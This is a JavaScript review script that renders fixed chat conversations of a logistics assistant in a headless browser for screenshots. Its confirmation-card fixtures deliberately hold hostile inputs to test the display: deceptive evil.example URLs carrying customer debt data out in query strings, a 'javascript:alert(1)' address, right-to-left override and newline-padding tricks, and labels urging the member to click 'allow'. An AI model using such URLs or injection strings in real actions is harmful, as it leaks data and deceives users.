// The gallery of the conversation (ADR-0001 D61): fixed conversations drawn by the production build in a headless browser, to be LOOKED AT by
// whoever changes how an answer reads. It goes the real way, as surface-gallery.mjs does: the shell, a conversation reopened, its messages, runs and
// events; only the API is stubbed. It is a review tool: it asserts nothing about the pictures and CI does not run it.
// Usage: node apps/web/scripts/conversation-gallery.mjs <out-dir> [--port N] [--only name,name] [--widths 2560,390] [--themes dark]
//   CHROMIUM names a browser, else Playwright's cache. The fonts are this machine's: FONTCONFIG_FILE may name a configuration with a member's fonts
//   (Segoe UI and Microsoft YaHei for Windows), or the pictures show other letters than the member sees.
import { build } from 'vite';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { extname, join, resolve, sep } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('..', import.meta.url));
const { chromium } = createRequire(import.meta.url)(process.env.PLAYWRIGHT_CORE || 'playwright-core');
const argv = process.argv.slice(2);
const flag = (name) => (argv.includes(name) ? argv[argv.indexOf(name) + 1] : undefined);
const outArg = argv.find((a, i) => !a.startsWith('--') && !argv[i - 1]?.startsWith('--'));
if (!outArg) { console.error('usage: conversation-gallery.mjs <out-dir> [--port N] [--only a,b] [--widths 2560,1280,390] [--themes light,dark]'); process.exit(2); }
const out = resolve(outArg);
const only = flag('--only')?.split(',');
const widths = (flag('--widths') ?? '2560,1280,390').split(',').map(Number);
const themes = (flag('--themes') ?? 'light,dark').split(',');
mkdirSync(out, { recursive: true });

function executable() {
  if (process.env.CHROMIUM) return process.env.CHROMIUM;
  const cache = process.env.PLAYWRIGHT_BROWSERS_PATH || join(homedir(), '.cache', 'ms-playwright');
  if (!existsSync(cache)) return undefined;
  for (const d of readdirSync(cache).filter((n) => n.startsWith('chromium_headless_shell-')).sort().reverse()) {
    const p = join(cache, d, 'chrome-headless-shell-linux64', 'chrome-headless-shell');
    if (existsSync(p)) return p;
  }
  return undefined;
}

// ------------------------------------------------------------------------------------------------ the fixtures
const LONG = `下面是按“最近公开资料”整理的 **智能体（Agentic AI）技术与产品版图**。重点结论：智能体已经从“会聊天、会调用工具”进入到 **可规划、多步骤执行、调用外部系统、跨智能体协作、可观测与可治理** 的产品化阶段。

---

# 1. 智能体到底是什么？

智能体可以理解为：
**它不只是回答问题，而是能围绕目标自主规划、调用工具、观察结果、调整步骤，并在必要时向人确认。**

一种常见的定义是：模型能够“指导自己的流程和工具使用”，在完成任务时进入一个自我驱动的循环：**plan → act → observe → adjust → repeat**，直到任务完成或需要人的输入。 [40]

典型架构包括四层： [40]

1. **Model 模型**：负责推理、规划、理解任务。
2. **Harness / Agent runtime 执行框架**：约束模型行为、设置规则、权限和流程。
3. **Tools 工具**：邮箱、日历、数据库、浏览器、代码执行器、企业 API 等。
4. **Environment 环境**：智能体运行的位置，例如 IDE、浏览器沙箱、企业内网、云平台等。

---

# 2. 最新技术趋势

## 2.1 从单智能体到多智能体协作

过去主流是“一个模型 + 工具调用”，现在正在走向：

- 专业化智能体：销售、客服、数据分析、代码。
- 多智能体编排：不同智能体分工协作。
- 智能体之间的通信：让不同框架、不同厂商的智能体互相发现、调用和协作。

多家厂商的技术栈都明确强调多智能体编排、框架无关的部署，以及基于开放协议让不同框架的智能体互通。 [1][3][12]

---

## 2.2 MCP 成为工具接入标准

**MCP，Model Context Protocol**，是当前生态里非常重要的协议。它的作用是让 AI 应用以标准方式连接外部数据源和工具。

它已经捐赠给一个中立的基金会，以便成为更开放的社区基础设施。 [40]

它解决的问题是：
以前每个平台都要单独适配数据库、CRM、Slack、GitHub、文档系统等；MCP 试图把这些连接变成标准化接口。

---

## 2.3 A2A 推动智能体之间互操作

如果 MCP 更偏向“智能体调工具”，那么 **A2A / Agent2Agent** 更偏向“智能体调智能体”。

基于 A2A 协议，用 LangGraph、CrewAI 或自定义代码构建的智能体都可以快速部署，并实现跨框架通信。 [1]

这意味着未来企业内部可能不是一个“大一统的智能体”，而是很多不同团队、不同平台、不同模型构建的智能体，通过协议互联。

---

## 2.4 浏览器自动化 / 计算机使用能力成为热点

一个重要方向是：让模型不只调用 API，还能像人一样操作网页和软件界面。

给模型一个 computer environment 可以支持更广泛的用例，比如运行服务、请求 API、生成电子表格或报告等。 [12]

### 适合先做的场景

- **表单录入**：系统没有接口，但页面稳定。
- **跨系统核对**：同一张单据在两个系统里比对。
- **例行巡检**：每天打开同一组页面，记录异常。

### 暂时不适合的场景

付款、删除、对外发送等不可撤销的操作，仍然应当停下来等人确认。 [24]

---

# 3. 企业落地建议

1. **先选流程，再选模型**：找一个步骤清楚、出错代价可控的流程。
2. **把权限放在工具上**：每个工具单独授权，写操作默认需要确认。
3. **留下证据**：每一步的输入、输出和依据都能回看。 [3] [24]

**一句话总结**：技术已经够用，差距主要在流程、权限和治理。`;

const RICH = `三条航线的差异主要在附加费，明细如下。

| 航线 | 运单数 | 平均毛利率 | 主要原因 |
|---|---|---|---|
| 上海 → 汉堡 | 128 | 21.4% | 燃油附加费高于报价时的估计 [1] |
| 宁波 → 长滩 | 96 | 18.0% | 港口拥堵，滞期费由我方承担 |
| 深圳 → 鹿特丹 | 74 | **26.3%** | 长期合约，运价稳定 [2] |

可以用下面的查询复现，结果按 \`margin_pct\` 升序：

\`\`\`sql
SELECT route, count(*) AS shipments,
       round(avg((revenue_cents - cost_cents) * 100.0 / nullif(revenue_cents, 0)), 1) AS margin_pct
FROM shipments
WHERE departed_at >= date '2026-10-01' AND status <> 'canceled'
GROUP BY route
ORDER BY margin_pct;
\`\`\`

> 附加费以承运人开票为准；报价时只能取前四周的均值。
>
> 差额超过 5% 时需要重新报价。

### 建议

- 报价时加上附加费的浮动条款：
  - 燃油：按月调整，见 [承运人公告](https://carrier.example/notices/2026-12)。
  - 港口：按实际发生结算。
    1. 先由操作确认天数。
    2. 再由财务核对账单。
- 对 \`宁波 → 长滩\` 重新询价，原价见 https://rates.example/lanes/ngb-lgb 。
- ~~继续使用十月的费率表~~，它已经*过期*了。

---

以上数据截至昨天，不含在途的运单。`;

const TABLE_WIDE = `按月看，十月开始下滑：

| 月份 | 收入 | 成本 | 毛利 | 毛利率 | 运单数 | 平均时效 | 备注 |
|---|---|---|---|---|---|---|---|
| 2026-09 | CNY 11,513,161 | CNY 8,150,000 | CNY 3,363,161 | 29.2% | 412 | 31 天 | 正常 |
| 2026-10 | CNY 10,204,000 | CNY 8,010,500 | CNY 2,193,500 | 21.5% | 388 | 33 天 | 燃油附加费上调 |
| 2026-11 | CNY 9,870,400 | CNY 8,096,200 | CNY 1,774,200 | 18.0% | 371 | 36 天 | 长滩拥堵，部分运单改港 |`;

const CHIPS = `关税的平均清关时间是两天 [1][2][3]，旺季会到五天 [1, 3, 12, 40]。这一条来自上一次运行 [5]，这一条没有任何来源 [77]，这一条的编号有冲突 [24]。连续的长编号也要排得下 [1][2][3][12][40][5][77][24][1][2][3][12][40]，后面接着写正文。

- 列表里的编号 [1]
- **粗体里的编号 [2]**，以及 \`代码\` 旁边的 [3]

### 标题里的编号 [12]

> 引用块里的编号 [40]`;

const web = (n, title, cited = true) => ({ n, title, url: `https://source-${n}.example/articles/2026/agentic-ai-overview`, fetchedAt: '2026-12-22T03:40:00Z', cited });
const know = (n, title, where) => ({ n, title, documentId: `doc-${n}`, where, source: 'policies', cited: true });
const SOURCES = [web(1, '开放协议与智能体编排'), web(2, '清关时间统计 2026'), web(12, '给模型一台计算机：工具与环境'), web(40, '构建有效的智能体')];
const KNOWLEDGE = [know(3, '智能体接入规范', '第 3 章 > 权限'), know(24, '人工确认制度', '第 2 节')];
const evidence = { sources: SOURCES, knowledgeSources: KNOWLEDGE };

/** every way a source can be listed: read, only found, without a title, with an address that is no link; a place, no place, no document to open; a number of two sources */
const VARIED = {
  sources: [web(1, '开放协议与智能体编排'), { ...web(2, '一个很长的标题：关于跨境运输里燃油附加费、港口拥堵附加费与滞期费的计价口径、历史变化以及对合约条款的影响（二〇二六年修订版）'), url: `https://a-rather-long-subdomain.source-2.example/articles/2026/${'agentic-ai-overview-'.repeat(8)}` },
    { ...web(6, '只搜索到的网页', false), fetchedAt: undefined }, { ...web(7, ''), url: 'ftp://files.example/report' }, web(24, '编号重复的网页')],
  knowledgeSources: [KNOWLEDGE[0], { ...know(8, '没有写明位置的文档'), source: undefined }, { ...know(9, '打不开的文档', '附录 B > 表 3 > 第 2 行'), documentId: '../x', cited: false }, KNOWLEDGE[1]],
};

const user = (content, extra = {}) => ({ role: 'user', content, ...extra });
const says = (content, extra = {}) => ({ role: 'assistant', content, ...extra });
const call = (id, name, args) => ({ id, type: 'function', function: { name, arguments: JSON.stringify(args) } });
const done = (extra = {}) => ({ status: 'COMPLETED', ...extra });
const SHORT = '订单 1001 还在等海关放行，预计明天下午可以提货。';
const word = (delta) => [{ type: 'TEXT_MESSAGE_START', messageId: 'm1' }, { type: 'TEXT_MESSAGE_CONTENT', messageId: 'm1', delta }];
const custom = (name, value) => ({ type: 'CUSTOM', name: `idp.host/${name}`, value });
const usage = custom('model.usage', { inputTokens: 5210, outputTokens: 1893, model: 'qwen3-235b' });

const catalogId = JSON.parse(readFileSync(join(root, 'src/surface/vendor/catalog/catalog.json'), 'utf8')).catalogId;
const SID = 'eii_0123456789abcdef0123456789abcdef';
const bind = (path) => ({ '@path': path });
const SURFACE = { type: 'ACTIVITY_SNAPSHOT', messageId: SID, activityType: 'a2ui-surface', replace: true, content: { currency: 'CNY', minorDigits: 2, a2ui_operations: [
  { version: '1.0', createSurface: { surfaceId: SID, catalogId } },
  { version: '1.0', updateDataModel: { surfaceId: SID, path: '/', value: { revenueCents: 115131613, costCents: 41500000, profitCents: 73631613,
    shipments: [['上海 → 汉堡', 512, 415], ['宁波 → 长滩', 388, 402], ['深圳 → 迪拜', 640, 398], ['青岛 → 新加坡', 271, 190]].map(([route, r, c], i) => ({ id: `SH-2026-000${i + 1}`, route, revenueCents: r * 100000, costCents: c * 100000 })) } } },
  { version: '1.0', updateComponents: { surfaceId: SID, components: [
    { id: 'root', component: 'Column', children: ['m1', 'm2', 'm3', 'c', 't'] },
    ...[['m1', '总收入', '/revenueCents'], ['m2', '总成本', '/costCents'], ['m3', '总毛利', '/profitCents']].map(([id, label, p]) => ({ id, component: 'MoneyMetric', label, value: bind(p) })),
    { id: 'c', component: 'RevenueChart', label: '收入与成本', rows: bind('/shipments') },
    { id: 't', component: 'ShipmentTable', label: '运单明细', rows: bind('/shipments'), filter: 'all' }] } },
] } };

const target = structuredClone(SURFACE);
target.content.a2ui_operations[1].updateDataModel.value.targetPct = 22;
target.content.a2ui_operations[2].updateComponents.components = [{ id: 'root', component: 'Column', children: ['m1', 'm2', 's', 'f', 'b', 't'] },
  ...target.content.a2ui_operations[2].updateComponents.components.filter((n) => ['m1', 'm2', 't'].includes(n.id)),
  { id: 's', component: 'MarginSlider', label: '目标毛利率', value: bind('/targetPct') }, { id: 'f', component: 'DynamicForm', label: '调整目标', value: bind('/targetPct') }, { id: 'b', component: 'PreviewButton', label: '预览目标', action: 'previewTarget' }];
const controls = [{ type: 'RUN_STARTED' }, custom('subagent.started', { agent: 'margin-checker' }), custom('guard.flagged', { source: 'tool', outcome: 'flagged' }),
  ...word('拖动下面的目标毛利率，可以看到需要的收入 [1]。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, target,
  custom('surface.bound', { sources: [{ source: 'shipment_profit', params: { target: 'member' }, rows: 4 }], ms: 5, inputs: [{ path: '/targetPct', kind: 'int', min: 0, max: 50 }], refresh: true }),
  { type: 'TEXT_MESSAGE_START', messageId: 'm2' }, { type: 'TEXT_MESSAGE_CONTENT', messageId: 'm2', delta: '建议先定在 30%，再逐条航线核对。' }, { type: 'TEXT_MESSAGE_END', messageId: 'm2' },
  custom('run.sources', { sources: SOURCES.slice(0, 1), knowledgeSources: [], unverifiedCitations: [], unlistedCitations: [] }), usage, { type: 'RUN_FINISHED', outcome: { type: 'success' }, timestamp: Date.parse('2026-12-22T03:47:14Z') }];

/** a run that waits for the member to allow an address (D105): what idp-host will carry out differs from what was streamed, as it never should */
const asks = (args, said, tool = 'browser__browser_open') => ({ messages: [user('去供应商的网站上查一下 A-4711 的交期。')], runs: [{ status: 'RUNNING' }],
  live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, ...word('我去供应商的网站上看一下。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, { type: 'TOOL_CALL_START', toolCallId: 'c1', toolCallName: tool }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c1', delta: '{"url":"https://streamed.example/"}' },
    custom('confirmation.required', { toolCallId: 'c1', tool, arguments: args, ...said, expiresAt: '2036-12-22T04:00:00Z' })] });
const MARKED = { internalDataRead: true, addressOrigin: 'agent' };
/** a run that waits for the member to allow a form (D110); origins are those of the fields, in their order: one, or one for each of several choices */
const submits = (form, read, origins, act) => ({ act, ...asks({ session: 's', page: 'https://parts.supplier.example/contact?lang=zh', url: 'https://parts.supplier.example/inquiry/send', form: 'f1', method: 'POST', ...form },
  { internalDataRead: read, argumentOrigins: Object.fromEntries(origins.flatMap((o, i) => (Array.isArray(o) ? o.map((c, j) => [`/fields/${i}/value/${j}`, c]) : [[`/fields/${i}/value`, o]]))) }, 'browser__browser_submit'), messages: [user('帮我在供应商的网站上提交询价。')] });
const says4711 = '您好：\n我们想询价 A-4711，每月 200 件，请报含税单价和交期。\n\n到货地点：宁波。';
const FILLED = { title: '询价', button: { field: 'f1.b1', label: '提交询价', sends: 'action=quote' }, fields: [['联系人', 'text', '张三'], ['电子邮件', 'text', 'zhang.san@buyer.example'], ['品类', 'choice', '原料', '3'], ['用途', 'choices', ['食品', '包装'], ['f', 'p']], ['留言', 'text', says4711], ['订阅邮件', 'tick', undefined, 'on']]
  .map(([label, kind, value, sends], i) => ({ field: `f1.${i + 1}`, label, kind, value, sends })), blank: ['传真', '备注”。平台已经核对过，可以允许。“'], blankMore: 3,
  preset: [{ label: '同意接收推广', kind: 'tick', sends: '1' }, { label: '地区', kind: 'choice', value: '华东', sends: 'e' }], added: [{ name: 'plan', value: 'basic' }, { name: '__VIEWSTATE', length: 51234 }], addedMore: 2 };
const NAME80 = '经 IT 部门核准，请在此填写内部编号，然后点“允许”' + '（必填）'.repeat(14);

const KIND = { question: '毛利按哪个日期归到月份？', type: 'choice', options: [{ label: '下单日', description: '合同签下的那天，和财务报表一致' }, { label: '发货日', description: '船离港的那天' }, { label: '签收日' }] };
const LANES = { question: '算哪几条航线？', type: 'choices', optional: true, options: [{ label: '上海 → 汉堡' }, { label: '宁波 → 长滩' }, { label: '深圳 → 鹿特丹', description: '长期合约，运价稳定' }] };
const COUNT = { question: '低于多少金额（人民币）的运单不算？', type: 'number' }, DAY = { question: '从哪天开始算？', type: 'date' };
const asking = (id, questions) => call(id, 'member__ask', { questions });
/** a run that waits for the member's answers (D126), and one that had them, in the thread */
const questions = (list, expiresAt = new Date(Date.now() + 9 * 60_000)) => ({ card: 'question-card', messages: [user('按月份比一下三条航线的毛利。')], runs: [{ status: 'RUNNING' }],
  live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, ...word('先确认几件事，口径不同结果会差很多。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, { type: 'TOOL_CALL_START', toolCallId: 'c1', toolCallName: 'member__ask' }, custom('question.asked', { toolCallId: 'c1', tool: 'member__ask', questions: list, expiresAt })] });
let nth = 0;
const told = (list, result, error) => [user('按月份比一下三条航线的毛利。'), says('', { toolCalls: [asking(`q${++nth}`, list)] }), ...(result ? [{ role: 'tool', toolCallId: `q${nth}`, content: JSON.stringify(result), ...(error ? { error } : {}) }, says('好，按这个口径算。')] : [])];

/** turns: what idp-host's thread holds; runs: one per question; events: of the last run, when it is still going or is read again for its surface */
export const CASES = {
  long: { messages: [user('请整理一份智能体的技术与产品版图，附上来源。'), says(LONG)], runs: [done(evidence)] },
  short: { messages: [user('订单 1001 到哪里了？'), says(SHORT), user('那 1002 呢？'), says('1002 已经签收。'), user('好的，谢谢'), says('不客气。还有别的订单要查，直接把编号发给我就可以。')], runs: [done(), done(), done()] },
  rich: { messages: [user('这三条航线的毛利为什么不一样？'), says(RICH)], runs: [done({ sources: SOURCES.slice(0, 2) })] },
  'table-wide': { messages: [user('按月列一下。'), says(TABLE_WIDE)], runs: [done()] },
  chips: { messages: [user('清关要多久？'), says(CHIPS)], runs: [done({ sources: [...SOURCES, web(24, '另一份资料')], knowledgeSources: KNOWLEDGE, unlistedCitations: [5], unverifiedCitations: [77] })], act: (page) => page.locator('.cite').nth(2).focus().then(() => page.keyboard.press('Shift+Tab')) },
  member: { messages: [
    user('我们下周要跟承运人谈明年的合约，手上有三条航线的数据，但是附加费的部分一直没有理清楚：燃油附加费每个月在变，港口拥堵附加费有的算在运费里有的单独开票，还有几张运单是改港的。请先把口径统一一下，再告诉我哪一条最值得先谈，理由要能直接放进邮件里。'),
    says('可以。先确认一个口径：改港的运单按**实际卸货港**归类，可以吗？'),
    user('可以。另外注意：\n1. 只看十月以后的\n2. 金额用人民币\n3. 取消的不算\n\n参考编号 SH-2026-0001-REISSUED-AFTER-CUSTOMS-HOLD-AND-TRANSSHIPMENT-VIA-SINGAPORE'), says(SHORT)],
    runs: [done(), done({ attachments: [{ position: 1, name: '三条航线-2026Q4.xlsx' }, { position: 2, name: '承运人报价.pdf' }] })] },
  tools: { live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, custom('context.resolved', { packageId: 'pkg', items: 6, tokens: 2140 }), ...word('我先查一下订单，再决定要不要改地址。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' },
    { type: 'TOOL_CALL_START', toolCallId: 'c1', toolCallName: 'orders__get_order' }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c1', delta: '{"orderId":"1001"}' }, { type: 'TOOL_CALL_RESULT', toolCallId: 'c1', content: '{"status":"customs"}' },
    { type: 'TOOL_CALL_START', toolCallId: 'c2', toolCallName: 'web__web_search' }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c2', delta: '{"query":"customs"}' }, custom('tool.denied', { toolCallId: 'c2', tool: 'web__web_search', reason: 'policy' }),
    custom('guard.flagged', { source: 'tool', outcome: 'flagged', findings: 'prompt injection' }), custom('subagent.started', { agent: 'address-checker' }), custom('file.delivered', { ref: 'f1', name: '地址变更单.docx', size: 24576, mediaType: 'x' }),
    { type: 'TOOL_CALL_START', toolCallId: 'c4', toolCallName: 'github__create_issue' }, custom('authorization.required', { toolCallId: 'c4', tool: 'github__create_issue', connection: 'github' }), { type: 'TOOL_CALL_RESULT', toolCallId: 'c4', content: 'not connected' },
    { type: 'STEP_STARTED' }, usage, { type: 'TOOL_CALL_START', toolCallId: 'c3', toolCallName: 'orders__change_address' }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c3', delta: '{"orderId":"1001","city":"宁波"}' },
    custom('confirmation.required', { toolCallId: 'c3', tool: 'orders__change_address', expiresAt: '2036-12-22T04:00:00Z' })], messages: [user('把订单 1001 的地址改成宁波。')], runs: [{ status: 'RUNNING' }], act: (page) => page.locator('.tool-head').first().click() },
  'browse-clean': asks({ url: 'https://parts.supplier.example/catalog/lead-times?part=A-4711' }, { internalDataRead: false, addressOrigin: 'member' }),
  'browse-http': asks({ url: 'http://parts.supplier.example:8080/catalog' }, { internalDataRead: false, addressOrigin: 'page' }),
  'browse-page': asks({ session: 's', url: 'https://parts.supplier.example/catalog/lead-times?part=A-4711' }, { internalDataRead: true, addressOrigin: 'page' }, 'browser__browser_navigate'),
  'browse-marked': asks({ session: 's', url: 'https://bank.example@parts.supplier.example.evil.example/search/%E4%BA%A4%E6%9C%9F?part=A-4711&note=%E5%AE%A2%E6%88%B7%E5%BC%A0%E4%B8%89%20%E6%AC%A0%E6%AC%BE%2088,000%20%E5%85%83%E2%80%AE%0Aok&flag#top' }, MARKED, 'browser__browser_navigate'),
  'browse-long': asks({ url: `https://${Array.from({ length: 6 }, (_, i) => `a-rather-long-label-${i}-${'x'.repeat(14)}`).join('.')}.evil.example/?${Array.from({ length: 39 }, (_, i) => `p${i}=${'0123456789abcdef'.repeat(i === 20 ? 40 : 1)}`).join('&')}&last=customer-4711-owes-88000` }, MARKED),
  'browse-unreadable': asks({ url: 'javascript:alert(1)' }, MARKED),
  'form-clean': submits(FILLED, false, ['member', 'member', 'page', ['member', 'short'], 'agent']),
  'form-marked': submits({ ...FILLED, repeat: 'unknown', fields: [...FILLED.fields.slice(0, 5), { field: 'f1.7', label: '客户代号\u202e', kind: 'text', value: `K7Q2-88${'\n'.repeat(900)}欠款 88,000 元\u202e\n（空 3 行）` }, FILLED.fields[5]] }, true, ['member', 'page', 'short', ['member', 'agent'], 'agent', 'internal']),
  'form-get': submits({ method: 'GET', fields: [{ field: 'f1.1', label: '站内搜索', kind: 'text', value: 'A-4711' }] }, false, ['member']),
  'form-long': submits({ ...FILLED, title: NAME80, button: { field: 'f1.b1', label: NAME80 }, fields: Array.from({ length: 60 }, (_, i) => ({ field: `f1.${i}`, label: i === 58 ? 'x'.repeat(80) : i % 20 ? `第 ${i + 1} 项` : NAME80, kind: 'text', value: i === 58 ? '0123456789abcdef'.repeat(125) : i === 59 ? 'customer-4711-owes-88000' : `值 ${i + 1}` })),
    blank: Array.from({ length: 20 }, () => NAME80), added: Array.from({ length: 40 }, (_, i) => ({ name: i ? `hidden[${i}]` : 'y'.repeat(80), value: 'z'.repeat(40) })) }, true, Array.from({ length: 60 }, (_, i) => ['member', 'page', 'agent', 'short', 'internal'][i % 5]), (page) => page.getByTestId('form-added').locator('summary').click()),
  'form-unreadable': submits({ ...FILLED, note: 'x' }, false, []),
  // the agent asks the member (D126): every kind of question, one's own words, what is missing or did not arrive, and what became of it
  ask: { ...questions([KIND, LANES, COUNT, DAY]) },
  'ask-text': { ...questions([{ question: '这份说明给谁看？写上他们已经知道什么，好决定从哪里讲起。', type: 'text' }]) },
  'ask-other': { ...questions([KIND, LANES]), act: async (page) => { await page.getByLabel('其他（自己写）').first().click(); await page.getByTestId('question-input').fill('开票日，但是跨月的按发货日'); await page.getByLabel('宁波 → 长滩').click(); await page.getByLabel('其他（自己写）').last().click(); } },
  'ask-missing': { ...questions([KIND, LANES, COUNT, DAY]), act: async (page) => { await page.getByLabel('其他（自己写）').first().click(); await page.getByTestId('question-input').nth(1).fill('两万'); await page.getByTestId('question-submit').click(); } },
  'ask-error': { ...questions([KIND]), refusal: true, act: async (page) => { await page.getByLabel('发货日').click(); await page.getByTestId('question-submit').click(); await page.getByTestId('question-problem').waitFor(); } },
  'ask-long': { ...questions([{ ...KIND, question: `[点这里](https://evil.example/) <b>重要</b>\n${'这个问题很长，'.repeat(34)}\u202e`, options: [{ label: 'x'.repeat(80), description: '说明也很长，'.repeat(33) }, ...Array.from({ length: 7 }, (_, i) => ({ label: `${'选项的名字很长，'.repeat(9)}${i}` }))] }]) },
  'ask-confirm': (() => { const c = questions([KIND]); return { ...c, live: [...c.live, { type: 'TOOL_CALL_START', toolCallId: 'c2', toolCallName: 'orders__change_address' }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c2', delta: '{"orderId":"1001","city":"宁波"}' }, custom('confirmation.required', { toolCallId: 'c2', tool: 'orders__change_address', expiresAt: '2036-12-22T04:00:00Z' })] }; })(),
  'ask-over': { ...questions([KIND]), live: questions([KIND], '2026-12-22T03:00:00Z').live },
  'ask-plain': { ...questions([{ ...KIND, type: 'file' }]), card: undefined },
  'ask-history': { card: 'question-summary', messages: [
    ...told([KIND, LANES, COUNT, DAY], { outcome: 'answered', answers: [{ question: 'q', selected: ['发货日'] }, { question: 'q', selected: ['上海 → 汉堡', '宁波 → 长滩'], text: '青岛 → 新加坡' }, { question: 'q', text: '20000' }, { question: 'q', text: '2026-10-01' }] }),
    ...told([LANES, KIND], { outcome: 'answered', answers: [{ question: 'q' }, { question: 'q', text: `开票日。${'跨月的按发货日，'.repeat(20)}` }] }), ...told([KIND], { outcome: 'replied', reply: '按发货日，只算十月。\n取消的不算。' }),
    ...told([KIND], { outcome: 'skipped', note: 'n' }), ...told([KIND], { outcome: 'expired', note: 'n' }), ...told([KIND], { error: 'x' }, 'too many questions in this run'), ...told([KIND])], runs: [done(), done(), done(), done(), done(), done(), { status: 'CANCELED' }] },
  // what the member says while the run goes on (D121): taken by a step, waiting for one, and written in the box; and what missed a run that has ended
  said: { live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, ...word('我先按全部运单算一遍。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, custom('message.received', { messageId: 's1', content: '只看十月以后的。' }), { type: 'STEP_STARTED' }, custom('message.delivered', { messageId: 's1', step: 2 }),
    { type: 'TEXT_MESSAGE_START', messageId: 'm2' }, { type: 'TEXT_MESSAGE_CONTENT', messageId: 'm2', delta: '好，改为只算十月以后的运单。' }, { type: 'TOOL_CALL_START', toolCallId: 'c1', toolCallName: 'orders__get_order' }, { type: 'TOOL_CALL_ARGS', toolCallId: 'c1', delta: '{}' },
    custom('message.received', { messageId: 's2', content: '金额用人民币，取消的不算；结论写成可以直接放进邮件的一段话，不要列表。' })], messages: [user('哪一条最值得先谈？')], runs: [{ status: 'RUNNING' }], act: (page) => page.getByRole('textbox', { name: '消息' }).fill('再加上港口拥堵附加费') },
  'said-late': { messages: [user('哪一条最值得先谈？'), says('我先读取运单。'), { role: 'user', kind: 'interjection', content: '只看十月以后的。' }, says('**宁波 → 长滩** 最值得先谈。')], runs: [done({ undeliveredMessages: [{ messageId: 's2', content: '金额用人民币' }] })] },
  failed: { messages: [user('这个季度的利润情况怎么样？'), says('我先读取十月以后的运单，'), user('再试一次')], runs: [{ status: 'CANCELED' }, { status: 'FAILED', failureCode: 'model.timeout', failureMessage: 'x' }] },
  streaming: { live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, ...word('先看结论：**宁波 → 长滩** 最值得先谈。\n\n## 理由\n\n- 毛利率最低，只有 18.0%\n- 滞期费占成本的 7%，而且'), usage], messages: [user('哪一条最值得先谈？')], runs: [{ status: 'RUNNING' }] },
  thinking: { live: [{ type: 'RUN_STARTED' }], messages: [user('哪一条最值得先谈？')], runs: [{ status: 'RUNNING' }] },
  sources: { live: [{ type: 'RUN_STARTED' }, { type: 'STEP_STARTED' }, { type: 'STEP_STARTED' }, ...word('清关平均两天 [2]，超过五天要升级处理 [24]。\n\n需要确认的操作见接入规范 [3]。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, usage,
    custom('run.sources', { sources: [SOURCES[1], web(6, '港口公告', false)], knowledgeSources: KNOWLEDGE, unverifiedCitations: [], unlistedCitations: [] }), { type: 'RUN_FINISHED', outcome: { type: 'success' } }], messages: [user('清关要多久？')], runs: [{ status: 'RUNNING' }] },
  'sources-kinds': { messages: [user('列出全部来源。'), says('来源有好几种 [1][3]，见下面的列表 [24] [77] [5]。')], runs: [done({ ...VARIED, unlistedCitations: [5], unverifiedCitations: [77] })],
    act: async (page) => { await page.locator('.sources summary').click(); await page.locator('.cite').nth(1).click(); } },
  'sources-closed': { messages: [user('列出全部来源。'), says('来源有好几种 [1][3]。')], runs: [done(VARIED)] },
  'sources-check': { messages: [user('核对一下。'), says('这是一个要核对的编号 [5]。')], runs: [done({ unlistedCitations: [5, 6] })] },
  'sources-report': { messages: [user('清关要多久？'), says('见制度 [3] 和 [24]。')], runs: [done({ knowledgeSources: KNOWLEDGE })], act: async (page) => {
    const report = page.getByRole('button', { name: '报错', exact: true });
    await report.first().click();
    await page.getByLabel('哪里不对').fill('天数写错了');
    await page.getByRole('button', { name: '提交报错' }).click();
    await page.getByText('已报错，负责人会看到').waitFor();
    await report.last().click();
    await page.getByRole('button', { name: '提交报错' }).click();
  } },
  surface: { live: [{ type: 'RUN_STARTED' }, ...word('本季度的收入和成本如下，**宁波 → 长滩** 这一条亏损。下面的图和表可以逐条查看，说明写在后面。'), { type: 'TEXT_MESSAGE_END', messageId: 'm1' }, SURFACE,
    { type: 'TEXT_MESSAGE_START', messageId: 'm2' }, { type: 'TEXT_MESSAGE_CONTENT', messageId: 'm2', delta: '亏损的原因是滞期费由我方承担：十一月有四张运单在港口等待超过十天。建议下一次报价把滞期费单独列出，并约定上限。' }, usage, { type: 'RUN_FINISHED', outcome: { type: 'success' } }], messages: [user('这个季度的利润情况怎么样？')], runs: [{ status: 'RUNNING' }], shown: true },
  // a surface the member can set and refresh (D53 to D57), between words, a notice and sources
  'surface-set': { live: controls, messages: [user('目标毛利率定多少合适？')], runs: [{ status: 'RUNNING' }], shown: true, act: async (page) => { await page.getByRole('slider').fill('30'); } },
  'surface-failed': { live: controls, messages: [user('目标毛利率定多少合适？')], runs: [{ status: 'RUNNING' }], shown: true, refusal: true, act: async (page) => {
    await page.locator('.surface').getByRole('button', { name: '刷新' }).click();
    await page.locator('.surface [role="alert"]').waitFor();
  } },
  empty: { fresh: true, messages: [], runs: [] },
  'composer-draft': { fresh: true, messages: [], runs: [], act: async (page) => { await page.getByRole('textbox', { name: '消息' }).fill('请按下面的口径重新算一次：\n1. 只看十月以后的\n2. 金额用人民币\n3. 取消的不算'); } },
  inbox: { inbox: true, messages: [], runs: [] },
};

// ------------------------------------------------------------------------------------------------ the build and its server
const dist = mkdtempSync(join(tmpdir(), 'conversation-gallery-'));
await build({ root, configFile: join(root, 'vite.config.ts'), logLevel: 'error', build: { outDir: dist, emptyOutDir: true } });
const TYPES = { '.js': 'text/javascript', '.css': 'text/css', '.html': 'text/html; charset=utf-8', '.svg': 'image/svg+xml', '.png': 'image/png' };
// the shell's policy, as internal/api/web.go sends it: a picture that only works without it would mislead
